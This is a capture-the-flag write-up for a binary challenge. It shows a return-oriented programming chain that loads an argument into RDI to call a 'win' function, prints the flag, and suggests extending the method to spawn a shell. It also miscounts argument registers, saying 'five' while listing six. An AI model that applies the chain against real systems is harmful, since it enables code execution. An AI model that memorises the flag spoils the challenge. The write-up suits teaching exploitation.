# Authoriser — solution

```
rectf26{4rgum3nt5_g0_1n_rd1}
```

## 1. What changed since the first overflow

```c
void win(unsigned long ticket) {
    if (ticket != 0xdeadbeefcafeUL) { puts("ticket rejected"); return; }
    ...
}
```

Jumping to `win` is not enough: `ticket` is the first argument, and on the
x86-64 System V ABI the first argument arrives in **RDI**, not on the stack. An
overflow controls the *return address* and the stack *above* it; it does not
touch RDI.

## 2. So put a value in RDI

Find a `pop rdi; ret` gadget — this binary ships one as the symbol
`pop_rdi_ret` so the challenge stays about the calling convention:

```bash
nm dist/poprdi | grep pop_rdi_ret
```

The chain:

```
'A' * 72 | pop rdi; ret | 0xdeadbeefcafe | ret | win
```

* `pop rdi; ret` pops the ticket into RDI and returns into whatever is next;
* the extra `ret` is the alignment fix again — `win` calls `fopen`, and glibc
  faults if the stack is 8 bytes off at the call;
* `win` runs with the right argument and prints the flag.

## 3. Result

```
ticket recorded
rectf26{4rgum3nt5_g0_1n_rd1}
```

## 4. Why this matters beyond the toy

Every real ROP chain is this, repeated: a gadget, some values, another gadget.
The first five arguments live in rdi, rsi, rdx, rcx, r8, r9 (note: `system()`
wants its command in rdi, which is why `pop rdi; ret` is the most valuable
gadget in the world of pwn). Once you can set arguments, a `ret2win` becomes a
`ret2system("/bin/sh")`, and from there a full shell.

## 5. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py --port 8106
```

## References

* System V AMD64 ABI, *Passing* (integer arguments in rdi, rsi, rdx, ...):
  <https://refspecs.linuxbase.org/elf/x86_64-abi-0.99.pdf>
* ROP Emporium, *callme* and *split* — the canonical "set an argument" tasks:
  <https://ropemporium.com/>
* pwntools `ROP` documentation: <https://docs.pwntools.com/en/stable/rop/rop.html>
* The stack alignment rule and why `movaps` faults:
  <https://wiki.osdev.org/System_V_ABI>
